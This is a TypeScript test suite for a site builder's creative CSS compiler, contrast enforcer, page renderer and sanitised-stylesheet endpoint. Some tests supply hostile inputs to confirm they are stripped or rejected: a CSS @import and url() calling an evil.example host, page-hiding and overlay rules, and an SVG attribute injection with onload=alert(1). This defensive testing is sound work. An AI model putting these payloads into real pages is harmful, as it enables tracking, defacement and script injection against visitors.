import assert from "node:assert/strict";
import { randomBytes, randomUUID } from "node:crypto";
import fs from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { after, before, test } from "node:test";
import dotenv from "dotenv";
import mongoose from "mongoose";
import { MongoMemoryReplSet } from "mongodb-memory-server";
import supertest from "supertest";
import {
  compileCreativeDesign,
  contrastRatio,
  enforceAccessibleTokens,
  type CreativeDesign,
} from "../src/services/creative-compiler.service";
import {
  autoPolishCreativeSpec,
  buildCreativePolishPrompt,
  evaluatePageGuardrails,
} from "../src/services/creative-critique.service";
import { renderStaticPage, type Snapshot } from "../src/services/static-template.service";
import { skillBlueprintDirective } from "../src/services/site-skill-profile";
import { reconcileImageFindings } from "../src/services/agents/quality-baseline";
import { assertRequest, assertResponse } from "./contract";

const origin = "http://127.0.0.1:5188";
let buildImagePrompt: typeof import("../src/services/image-studio.service").buildImagePrompt;
const password = `Creative-${randomBytes(16).toString("hex")}`;
let storage: string | undefined;
let mongo: MongoMemoryReplSet | undefined;
let app: ReturnType<typeof import("../src/app").createApp>;
let owner: Awaited<ReturnType<typeof account>>;

class Client {
  private readonly cookies = new Map<string, string>();
  make(method: "GET" | "POST" | "PUT" | "PATCH", url: string) {
    const api = supertest(app);
    const methods = { GET: api.get, POST: api.post, PUT: api.put, PATCH: api.patch };
    return methods[method]("/api/v1" + url)
      .set("Origin", origin)
      .set("Cookie", [...this.cookies].map(([k, v]) => `${k}=${v}`).join("; "))
      .set("X-CSRF-Token", this.cookies.get("gs_csrf") ?? "");
  }
  async json(method: "GET" | "POST" | "PUT" | "PATCH", url: string, status: number, data?: object) {
    let req = this.make(method, url);
    if (data) req = req.send(data);
    const response = await req;
    assert.equal(
      response.status,
      status,
      `${method} ${url}: expected ${status}, got ${response.status} (${response.body?.error?.code ?? ""})`,
    );
    assertResponse(method, url, status, response.body, response.type);
    for (const line of (response.headers["set-cookie"] ?? []) as string[]) {
      const [k, v] = line.split(";")[0].split("=");
      this.cookies.set(k, v);
    }
    return response;
  }
}

async function account(name: string) {
  const client = new Client();
  const email = `${randomUUID()}@example.invalid`;
  const reg = await client.json("POST", "/auth/register", 202, {
    email,
    password,
    name,
    organizationName: name,
    locale: "en",
  });
  const mail = await client.json("GET", `/dev/mail/${reg.body.data.devReceipt}`, 200);
  await client.json("POST", "/auth/verify-email", 200, {
    token: new URL(mail.body.data.text).searchParams.get("token"),
  });
  await client.json("POST", "/auth/login", 200, { email, password });
  const { organizationId } = (await client.json("GET", "/auth/me", 200)).body.data;
  return { client, organizationId: String(organizationId) };
}

before(async (t) => {
  t.mock.method(dotenv, "config", () => ({ parsed: {} }));
  storage = await fs.mkdtemp(path.join(os.tmpdir(), "globalsite-s49-creative-"));
  Object.assign(process.env, {
    NODE_ENV: "test",
    PUBLIC_URL: origin,
    STORAGE_ROOT: storage,
    STORAGE_DRIVER: "local",
    SMTP_HOST: "",
    CREDENTIAL_ENCRYPTION_KEY: randomBytes(32).toString("base64"),
  });
  mongo = await MongoMemoryReplSet.create({
    replSet: { count: 1, storageEngine: "wiredTiger" },
    binary: { version: process.env.MONGOMS_VERSION ?? "7.0.14" },
  });
  process.env.MONGODB_URI = mongo.getUri("globalsite");
  await (await import("../src/db")).connectDatabase(process.env.MONGODB_URI);
  ({ buildImagePrompt } = await import("../src/services/image-studio.service"));
  app = (await import("../src/app")).createApp();
  owner = await account("Creative Studio Owner");
});

after(async () => {
  await mongoose.disconnect();
  await mongo?.stop();
  if (storage) {
    assert.equal(path.dirname(storage), path.resolve(os.tmpdir()));
    assert.match(path.basename(storage), /^globalsite-s49-creative-/);
    await fs.rm(storage, { recursive: true, force: true });
  }
});

// ── Unit Tests: AST Security, WCAG Contrast, Primitives, Auto-Polish ────────

test("S49-C1 security AST compiler: strips XSS/url()/@import/fixed while preserving scoped bespoke grid & gradient CSS", () => {
  const maliciousSpec: CreativeDesign = {
    version: "creative-v1",
    conceptName: "Swiss Obsidian Hydraulic Studio",
    moodSummary: "High-contrast deep steel architectural grid with crisp silver rules.",
    tokens: {
      bgCanvas: "#f4f5f7",
      bgSurface: "#ffffff",
      bgContrast: "#0b0f17",
      inkPrimary: "#111827",
      inkSecondary: "#4b5563",
      inkOnContrast: "#f8fafc",
      accent: "#2563eb",
      accentInk: "#ffffff",
      hairline: "#d1d5db",
      displayFont: "space-grotesk",
      bodyFont: "inter",
      monoFont: "jetbrains-mono",
      radiusPx: 2,
      sectionGapPx: 92,
    },
    bespokeCss: `
      @import url("https://evil.example/steal.css");
      html { display: none; }
      .bento-grid {
        grid-template-columns: 1.4fr 1fr;
        gap: 24px;
        background-image: linear-gradient(135deg, #0b0f17 0%, #172033 100%);
        background: url("https://evil.example/tracker.png");
        position: fixed;
        z-index: 999999;
      }
      .bento-card:hover {
        transform: translateY(-3px);
        transition: transform 0.2s ease;
      }
      @media (max-width: 820px) {
        .bento-grid { grid-template-columns: 1fr; }
      }
    `,
    imageMood: "Cool brushed titanium rim lighting on deep marine obsidian.",
  };

  const compiled = compileCreativeDesign(maliciousSpec);
  assert.ok(compiled);
  assert.match(compiled.hash, /^[a-f0-9]{16}$/);
  assert.ok(!compiled.css.includes("@import"), "must block @import");
  assert.ok(!compiled.css.includes("url("), "must block url()");
  assert.ok(!compiled.css.includes("position: fixed"), "must block position: fixed");
  assert.ok(!compiled.css.includes("999999"), "must clamp/drop unsafe z-index");
  assert.ok(!compiled.css.includes("html {"), "must block html selector");
  assert.ok(compiled.css.includes(".creative-site .bento-grid"), "must scope selectors under .creative-site");
  assert.ok(compiled.css.includes("linear-gradient(135deg"), "must keep safe CSS gradients");
  assert.ok(compiled.css.includes("@media (max-width: 820px)"), "must keep safe @media breakpoints");
  assert.ok(compiled.warnings.length >= 2);
});

test("S49-C1 WCAG AA contrast enforcer: auto-heals low-contrast token pairs to >= 4.5:1", () => {
  const { tokens, adjustments } = enforceAccessibleTokens({
    bgCanvas: "#faf9f5",
    bgSurface: "#ffffff",
    bgContrast: "#0e1116",
    inkPrimary: "#d8d6cf", // unreadable on #faf9f5!
    inkSecondary: "#e2e0d8", // unreadable!
    inkOnContrast: "#1e222b", // unreadable on #0e1116!
    accent: "#1d4ed8",
    accentInk: "#1e3a8a", // unreadable on #1d4ed8!
    hairline: "#e5e7eb",
    displayFont: "cormorant",
    bodyFont: "inter",
    monoFont: "jetbrains-mono",
    radiusPx: 6,
    sectionGapPx: 84,
  });

  assert.equal(adjustments.length, 4);
  assert.ok(contrastRatio(tokens.inkPrimary, tokens.bgCanvas) >= 4.5);
  assert.ok(contrastRatio(tokens.inkSecondary, tokens.bgCanvas) >= 4.5);
  assert.ok(contrastRatio(tokens.inkOnContrast, tokens.bgContrast) >= 4.5);
  assert.ok(contrastRatio(tokens.accentInk, tokens.accent) >= 4.5);
});

test("S49-C1 primitives + same-industry dual-brand bespoke differentiation + legacy byte-invariance", () => {
  const baseSnapshot = (creative?: CreativeDesign): Snapshot => ({
    site: {
      id: "s1",
      name: "Vortex Valves",
      templateId: "machinery",
      language: "en",
      brandColor: "#14242b",
      buyerProfile: { buyingJourney: "technical-selection" },
      designDirection: {
        visualStyle: "industrial",
        density: "comfortable",
        ...(creative ? { creative } : {}),
      },
    },
    pages: [
      {
        id: "p1",
        nodeKey: "home",
        path: "/",
        type: "home",
        title: "Vortex Precision Valves",
        presentation: {
          navigationLabel: "Home",
          headline: "Valves engineered for process uptime.",
          summary: "Certified 316L stainless valves for chemical and cryogenic lines.",
          primaryActionLabel: "Request quote",
          primaryActionTarget: "inquiry",
          ...(creative ? { creative } : {}),
        },
        blocks: [
          {
            key: "bento-1",
            type: "bento-grid",
            heading: "Engineering highlights",
            items: [
              { title: "Zero-leak stem seal", body: "Live-loaded graphite packing.", refs: [] },
              { title: "7-day air sample", body: "Evaluation units shipped globally.", refs: [] },
            ],
          },
          {
            key: "comp-1",
            type: "compliance-strip",
            heading: "Verified compliance",
            refs: [{ factId: "f1", revision: 1 }],
            items: [
              {
                title: "ISO 9001:2015",
                body: "Audited quality management system.",
                refs: [{ factId: "f1", revision: 1 }],
              },
            ],
          },
          {
            key: "scen-1",
            type: "application-scenarios",
            heading: "Industry deployments",
            items: [{ title: "LNG Cryogenic Lines", body: "-196°C extended bonnet duty.", refs: [] }],
          },
          {
            key: "swatch-1",
            type: "material-swatches",
            heading: "Alloy grades",
            items: [{ title: "ASTM A351 CF8M", body: "Corrosion-resistant 316L stainless.", refs: [] }],
          },
        ],
      },
    ],
    facts: [{ id: "f1", subjectType: "organization", type: "company.certification", value: "ISO 9001:2015", status: "confirmed", revision: 1 }],
    settings: { canonicalBaseUrl: "https://example.invalid" },
    assets: {},
    createdAt: "2026-12-11T00:00:00Z",
  });

  // Without creative -> no creative-site class
  const plainSnap = baseSnapshot();
  const plainHtml = renderStaticPage(plainSnap, plainSnap.pages[0]);
  assert.ok(!plainHtml.includes("creative-site"));
  assert.ok(plainHtml.includes('class="bento-grid"'));
  assert.ok(plainHtml.includes('class="compliance-strip"'));
  assert.ok(plainHtml.includes('class="scenario-grid"'));
  assert.ok(plainHtml.includes('class="swatch-grid"'));

  // Two distinct creative specs for the SAME industry yield completely distinct compiled hashes & tokens
  const brandACreative: CreativeDesign = {
    version: "creative-v1",
    conceptName: "Obsidian Deep-Sea Hydraulic",
    moodSummary: "Dark Swiss industrial contrast with cold steel precision.",
    tokens: {
      bgCanvas: "#0d1117",
      bgSurface: "#161b22",
      bgContrast: "#05070b",
      inkPrimary: "#f0f6fc",
      inkSecondary: "#9ca3af",
      inkOnContrast: "#ffffff",
      accent: "#38bdf8",
      accentInk: "#082f49",
      hairline: "#30363d",
      displayFont: "space-grotesk",
      bodyFont: "inter",
      monoFont: "jetbrains-mono",
      radiusPx: 0,
      sectionGapPx: 96,
    },
    bespokeCss: ".bento-card { border-width: 1px; }",
    imageMood: "Cold marine steel studio chiaroscuro.",
  };

  const brandBCreative: CreativeDesign = {
    version: "creative-v1",
    conceptName: "Nordic Warm-Stone Valve Atelier",
    moodSummary: "Warm alabaster architectural gallery with brushed copper accents.",
    tokens: {
      bgCanvas: "#f5f2eb",
      bgSurface: "#ffffff",
      bgContrast: "#241f1c",
      inkPrimary: "#1c1917",
      inkSecondary: "#57534e",
      inkOnContrast: "#fafaf9",
      accent: "#9a4d2a",
      accentInk: "#ffffff",
      hairline: "#d6d3d1",
      displayFont: "cormorant",
      bodyFont: "plus-jakarta",
      monoFont: "jetbrains-mono",
      radiusPx: 12,
      sectionGapPx: 76,
    },
    bespokeCss: ".bento-card { border-radius: 14px; }",
    imageMood: "Warm northern daylight over limestone and brushed bronze.",
  };

  const compiledA = compileCreativeDesign(brandACreative)!;
  const compiledB = compileCreativeDesign(brandBCreative)!;
  assert.notEqual(compiledA.hash, compiledB.hash);
  assert.notEqual(compiledA.tokens.displayFont, compiledB.tokens.displayFont);

  const snapA = baseSnapshot(brandACreative);
  const htmlA = renderStaticPage(snapA, snapA.pages[0]);
  assert.ok(htmlA.includes("creative-site"));
});

test("S49-C1 5-in-1 runtime prompt & image studio wiring + Playwright visual critique auto-polish", () => {
  const directive = skillBlueprintDirective("industrial-flagship");
  assert.match(directive, /industrial-flagship/);
  assert.match(directive, /maxHomeBlocks=/);
  assert.match(directive, /NEVER as a rigid clone template/i);

  const campaignPrompt = buildImagePrompt({
    subject: "316L stainless ball valve",
    composition: "campaign",
    palette: "obsidian",
    skillId: "industrial-flagship",
    artDirectionNote: "Brushed dark bronze specular accents.",
  });
  assert.match(campaignPrompt, /Brushed dark bronze specular accents/);

  const stillLifePrompt = buildImagePrompt({
    subject: "316L stainless ball valve",
    composition: "still-life",
    palette: "obsidian",
    skillId: "industrial-flagship",
    artDirectionNote: "Brushed dark bronze specular accents.",
  });
  // Still-life must NOT inherit dark campaign mood
  assert.ok(!stillLifePrompt.includes("Brushed dark bronze specular accents"));

  // Critique + Auto-Polish test
  const report = evaluatePageGuardrails([
    {
      label: "desktop",
      width: 1440,
      height: 900,
      horizontalOverflowPx: 0,
      heroHeightPx: 980,
      heroImgHeightPx: 720,
      ctaVisibleAboveFold: false,
      trustBarHasEllipsis: false,
      emptyQuoteBarVisible: false,
      previewInvalidInFooter: false,
      maxSectionPaddingPx: 164,
      navLinkWrapped: false,
    },
    {
      label: "mobile",
      width: 390,
      height: 844,
      horizontalOverflowPx: 18,
      heroHeightPx: 760,
      heroImgHeightPx: 400,
      ctaVisibleAboveFold: true,
      trustBarHasEllipsis: false,
      emptyQuoteBarVisible: false,
      previewInvalidInFooter: false,
      maxSectionPaddingPx: 80,
      navLinkWrapped: false,
    },
  ]);

  assert.equal(report.passed, false);
  assert.ok(report.hardFailures.some((f) => f.includes("mobile_horizontal_overflow")));

  const polished = autoPolishCreativeSpec(
    {
      version: "creative-v1",
      conceptName: "Draft Concept",
      moodSummary: "Initial unpolished concept.",
      tokens: {
        bgCanvas: "#ffffff",
        bgSurface: "#f9fafb",
        bgContrast: "#0f172a",
        inkPrimary: "#0f172a",
        inkSecondary: "#475569",
        inkOnContrast: "#f8fafc",
        accent: "#2563eb",
        accentInk: "#ffffff",
        hairline: "#e2e8f0",
        displayFont: "inter",
        bodyFont: "inter",
        monoFont: "jetbrains-mono",
        radiusPx: 4,
        sectionGapPx: 120,
      },
      bespokeCss: "",
    },
    report,
    1,
  );
  assert.equal(polished.creative.tokens.sectionGapPx, 72);
  assert.ok(polished.compiled.css.includes("overflow-x: clip"));
  assert.ok(polished.appliedFixes.length >= 3);
  assert.match(buildCreativePolishPrompt(polished.creative, report), /mobile_horizontal_overflow/);
});

test("S49-C1 HTTP strict-CSP stylesheet endpoint: GET /pages/:id/creative.css serves sanitized text/css", async () => {
  const created = await owner.client.json("POST", "/sites", 201, {
    name: "Creative Flow Co",
    templateId: "machinery",
    targetMarkets: ["Germany"],
    language: "en",
    brandColor: "#14242b",
    logoId: null,
    productIds: [],
  });
  const siteId = created.body.data.id;

  await owner.client.json("PUT", `/sites/${siteId}/plan`, 200, {
    revision: 1,
    nodes: [
      {
        key: "home",
        path: "/",
        title: "Home",
        type: "home",
        parentKey: null,
        productId: null,
        keywords: ["valves"],
        intent: "source",
      },
    ],
    keywords: [],
    clusters: [],
  });

  const createdPage = await owner.client.json("POST", `/sites/${siteId}/pages`, 201, {
    nodeKey: "home",
  });
  const homePage = createdPage.body.data;
  assert.ok(homePage?.id);

  const update = {
    revision: homePage.revision,
    data: {
      title: "Creative Flow Co",
      metaDescription: "Precision fluid valves for process plants.",
      presentation: {
        navigationLabel: "Home",
        headline: "Precision fluid valves.",
        summary: "Built for European process engineering lines.",
        primaryActionLabel: "Request quote",
        visualStyle: "industrial",
        heroLayout: "split",
        designNotes: "Bespoke test.",
        creative: {
          version: "creative-v1",
          conceptName: "Nordic Slate Lab",
          lightingMood: "nordic-daylight",
          brandMark: {
            concept: "Private triangular aperture",
            wordmarkCase: "original",
            wordmarkTracking: "normal",
            primitives: [{ type: "path", d: "M6 32L20 6L34 32Z" }],
          },
          moodSummary: "Crisp slate surfaces and generous architectural margins.",
          tokens: {
            bgCanvas: "#f6f7f9",
            bgSurface: "#ffffff",
            bgContrast: "#101622",
            inkPrimary: "#0f172a",
            inkSecondary: "#475569",
            inkOnContrast: "#f8fafc",
            accent: "#0f766e",
            accentInk: "#ffffff",
            hairline: "#cbd5e1",
            displayFont: "space-grotesk",
            bodyFont: "inter",
            monoFont: "jetbrains-mono",
            radiusPx: 4,
            sectionGapPx: 84,
          },
          bespokeCss: ".bento-card { border-radius: 6px; } @import url('https://bad.invalid/x.css');",
        },
      },
      refs: [],
      blocks: [
        {
          key: "intro",
          type: "bento-grid",
          heading: "Why engineers specify us",
          body: "",
          table: null,
          faq: [],
          assetId: null,
          alt: "",
          refs: [],
          items: [
            {
              title: "In-house CNC machining",
              body: "Full traceability from raw bar stock to tested valve.",
              assetId: null,
              alt: "",
              href: null,
              refs: [],
            },
          ],
        },
      ],
    },
  };
  const endpoint = "/pages/" + homePage.id;
  const injected = structuredClone(update);
  injected.data.presentation.creative.brandMark.primitives[0].d += '" onload="alert(1)';
  const invalid = await owner.client.make("PATCH", endpoint).send(injected);
  assert.equal(invalid.status, 400);
  assertRequest("PATCH", endpoint, update);
  await owner.client.json("PATCH", endpoint, 200, update);
  const previewRes = await owner.client.json("GET", `/pages/${homePage.id}/preview`, 200);
  assert.match(previewRes.body.data.html, /M6 32L20 6L34 32Z/);
  assert.doesNotMatch(previewRes.body.data.html, /Private triangular aperture/);
  assert.match(previewRes.body.data.creativeHash, /^[a-f0-9]{16}$/);
  assert.ok(previewRes.body.data.html.includes("creative-site"));

  const cssRes = await owner.client.make("GET", `/pages/${homePage.id}/creative.css`);
  assert.equal(cssRes.status, 200);
  assert.match(cssRes.headers["content-type"], /text\/css/);
  assert.equal(cssRes.headers["x-content-type-options"], "nosniff");
  assert.ok(cssRes.text.includes(".creative-site"));
  assert.ok(cssRes.text.includes("--cr-accent: #0f766e"));
  assert.ok(!cssRes.text.includes("@import"));
  assert.ok(!cssRes.text.includes("url("));
});

test("S49-C2 logo design craft: integrates MIT monochrome-first, 16px favicon legibility, and anti-cliché rules", async () => {
  const { defaultLogoDesign, logoSubject } = await import(
    "../src/services/site-media.service"
  );
  const medtechLogo = defaultLogoDesign({
    name: "Aurelia MedTech",
    skillId: "medtech-clinical",
    designDirection: {
      creative: {
        tokens: { inkPrimary: "#0A1E2F", accent: "#0069A7" },
      },
    },
  });
  assert.deepEqual(medtechLogo.colors, ["#0A1E2F", "#0069A7"]);
  assert.ok(medtechLogo.keywords.includes("clinical precision"));
  assert.match(medtechLogo.concept ?? "", /16px favicon/i);

  const subj = logoSubject(medtechLogo, 0);
  assert.match(subj, /monochrome/i);
  assert.match(subj, /16px favicon/i);
  assert.match(subj, /cliché|globes|handshakes/i);

  const imgPrompt = buildImagePrompt({
    subject: subj,
    composition: "logo",
    palette: "cobalt",
  });
  assert.match(imgPrompt, /16px favicon/i);
  assert.match(imgPrompt, /12%/);
  assert.match(imgPrompt, /globes|lightbulbs|handshakes/i);
});

test("S49-C3 real-model hardening: composition gate accepts S49-C1 primitives and repair strips hallucinated assetIds", async () => {
  const { compositionIssues } = await import(
    "../src/services/site-composition.service"
  );
  const { normalizeNullableAxes, repairGeneratedPage } = await import(
    "../src/services/agents/validation"
  );
  const normalized = normalizeNullableAxes({
    presentation: {
      headline: "Clinical Diagnostics",
      creative: null,
    },
  }) as any;
  assert.equal("creative" in normalized.presentation, false);

  const compIssues = compositionIssues(
    {
      title: "Vespera Diagnostics",
      metaDescription: "Clinical IVD instrumentation built in ISO Class 7 cleanrooms.",
      presentation: {
        navigationLabel: "Home",
        headline: "Optical hematology precision.",
        summary: "Benchtop clinical analyzers engineered for hospital central laboratories worldwide.",
        primaryActionLabel: "Request Dossier",
        visualStyle: "industrial",
        heroLayout: "split",
      },
      refs: [],
      blocks: [
        {
          key: "hero",
          type: "image",
          heading: "Vespera optical analyzer platform for European hospital central laboratories and diagnostic networks",
          body: "Benchtop optical hematology and immunoassay platforms engineered inside ISO Class 7 cleanrooms with full regulatory traceability and rapid distributor commissioning across European and North American hospital central laboratories.",
          assetId: null,
          alt: "Vespera optical analyzer",
          refs: [],
          items: [],
          table: null,
          faq: [],
        },
        {
          key: "reg",
          type: "compliance-strip",
          heading: "Medical regulatory readiness",
          body: "Certified to ISO 13485:2016 and EU MDR 2017/745 Class IIa requirements for global hospital procurement teams.",
          assetId: null,
          alt: "",
          refs: [],
          items: [
            {
              title: "ISO 13485:2016",
              body: "Audited quality management system with full lot traceability and design history file documentation for every serialized diagnostic instrument.",
              assetId: null,
              alt: "",
              href: null,
              refs: [],
            },
          ],
          table: null,
          faq: [],
        },
        {
          key: "discover",
          type: "bento-grid",
          heading: "Diagnostic platforms",
          body: "Explore our three core benchtop and point-of-care diagnostic systems engineered for high-throughput laboratories.",
          assetId: null,
          alt: "",
          refs: [],
          items: [
            {
              title: "VX-420 Optical Analyzer",
              body: "Multi-spectral benchtop hematology analyzer delivering consistent optical repeatability and bidirectional hospital LIS integration for busy central labs.",
              assetId: null,
              alt: "",
              href: "/products/vx-420",
              refs: [],
            },
          ],
          table: null,
          faq: [],
        },
        {
          key: "scenarios",
          type: "application-scenarios",
          heading: "Clinical environments",
          body: "Deployed across hospital central diagnostics, ICU triage rooms, and high-volume reference laboratory networks.",
          assetId: null,
          alt: "",
          refs: [],
          items: [
            {
              title: "Hospital Central Labs",
              body: "Continuous-duty hematology and microfluidic sample preparation engineered for demanding round-the-clock clinical diagnostic workflows.",
              assetId: null,
              alt: "",
              href: null,
              refs: [],
            },
          ],
          table: null,
          faq: [],
        },
        {
          key: "cta",
          type: "cta",
          heading: "Request technical file",
          body: "Contact our clinical engineering team for evaluation units, regulatory documentation, and regional distribution terms.",
          assetId: null,
          alt: "",
          refs: [],
          items: [],
          table: null,
          faq: [],
        },
      ],
    } as any,
    "home",
  );
  assert.equal(compIssues.length, 0, `Unexpected composition issues: ${JSON.stringify(compIssues)}`);

  const fakeRun = {
    inputSnapshot: {
      products: [{ id: "6b1111111111111111111111", name: "VX-420", assetIds: ["6b2222222222222222222222"] }],
      facts: [],
    },
    steps: [],
  } as any;
  const repaired = repairGeneratedPage(
    fakeRun,
    {
      title: "VX-420",
      metaDescription: "VX-420",
      refs: [],
      blocks: [
        {
          key: "hero",
          type: "image",
          heading: "Hero",
          body: "",
          assetId: "6b1111111111111111111111", // hallucinated product ID!
          alt: "Hero",
          refs: [],
          items: [
            { title: "Valid", body: "Valid", assetId: "6b2222222222222222222222", alt: "", href: null, refs: [] },
            { title: "Bogus", body: "Bogus", assetId: "6b9999999999999999999999", alt: "", href: null, refs: [] },
          ],
          table: null,
          faq: [],
        },
      ],
    } as any,
    { type: "home", productIds: ["6b1111111111111111111111"], paths: ["/"] },
  );
  assert.equal(repaired.blocks[0].assetId, null);
  assert.equal(repaired.blocks[0].items?.[0].assetId, "6b2222222222222222222222");
  assert.equal(repaired.blocks[0].items?.[1].assetId, null);
});

test("S49-C3 creative compiler preserves minified @media, :root vars, bridges pack tokens, and guarantees 375px stacking", () => {
  const compiled = compileCreativeDesign({
    version: "creative-v1",
    conceptName: "Cleanroom Optical Qualification",
    moodSummary: "Ice-white surgical canvas with cerulean accents and navy contrast hero.",
    tokens: {
      bgCanvas: "#F7FAFC",
      bgSurface: "#FFFFFF",
      bgContrast: "#071A2B",
      inkPrimary: "#0A2233",
      inkSecondary: "#506575",
      inkOnContrast: "#F4F9FC",
      accent: "#0069A7",
      accentInk: "#FFFFFF",
      hairline: "#D8E4EC",
      displayFont: "plus-jakarta",
      bodyFont: "inter",
      monoFont: "jetbrains-mono",
      radiusPx: 3,
      sectionGapPx: 88,
    },
    bespokeCss:
      ":root{--s49c-navy:#071A2B}.compliance-strip{display:grid;grid-template-columns:repeat(4,minmax(0,1fr))}@media(max-width:560px){.compliance-strip{grid-template-columns:1fr}}",
  });
  assert.ok(compiled);
  assert.match(compiled.css, /@media\(max-width:560px\)/);
  assert.match(compiled.css, /\.creative-site\s*\{\s*--s49c-navy:\s*#071A2B;/);
  assert.match(compiled.css, /--pp-copper:\s*#0069A7;/);
  assert.match(compiled.css, /--pp-ink:\s*#071A2B;/);
  assert.match(compiled.css, /--fl-signal:\s*#0069A7;/);
  assert.match(compiled.css, /\.site-header\s*\{\s*background:\s*var\(--cr-surface\);/);
  assert.match(compiled.css, /@media\s*\(max-width:\s*767px\)/);
  assert.match(compiled.css, /overflow-x:\s*clip;/);
});

test("S49-C3 reconcileImageFindings downgrades illustrative-only imagery errors to warnings when autoImages rendered cleanly", () => {
  const metrics = [
    {
      width: 1440,
      images: 3,
      brokenImages: 0,
      conceptImages: 1,
      sections: [{ id: "block-hero", images: 1, broken: 0, concepts: 1 }],
    },
  ];
  const findings = [
    {
      blockKey: "hero-image",
      code: "imagery",
      severity: "error",
      recommendation:
        "The hero is an illustrative/concept image, and the page has no real VX-420 gallery. Add approved product photography.",
    },
    {
      blockKey: null,
      code: "layout",
      severity: "error",
      recommendation: "At 375px the page reports horizontal overflow.",
    },
  ];
  const reconciled = reconcileImageFindings(findings, metrics);
  assert.equal(reconciled.length, 2);
  assert.equal(reconciled[0].severity, "warning");
  assert.equal(reconciled[1].severity, "error");

  const brokenReconciled = reconcileImageFindings(findings, [
    { width: 1440, images: 3, brokenImages: 1, conceptImages: 1 },
  ]);
  assert.equal(brokenReconciled[0].severity, "error");

  // Pilot sample navigation & verified-procurement phrasing advice downgrade to warning
  const pilotReconciled = reconcileImageFindings(
    [
      { blockKey: null, code: "navigation", severity: "error", recommendation: "Sibling routes missing in pilot." },
      { blockKey: "moq", code: "procurement", severity: "error", recommendation: "Scope MOQ by model." },
      { blockKey: "material", code: "content_thin", severity: "error", recommendation: "Placeholder text remains." },
    ],
    metrics,
    { pilotSample: true, hasValidationErrors: false },
  );
  assert.equal(pilotReconciled[0].severity, "warning");
  assert.equal(pilotReconciled[1].severity, "warning");
  assert.equal(pilotReconciled[2].severity, "error");
});
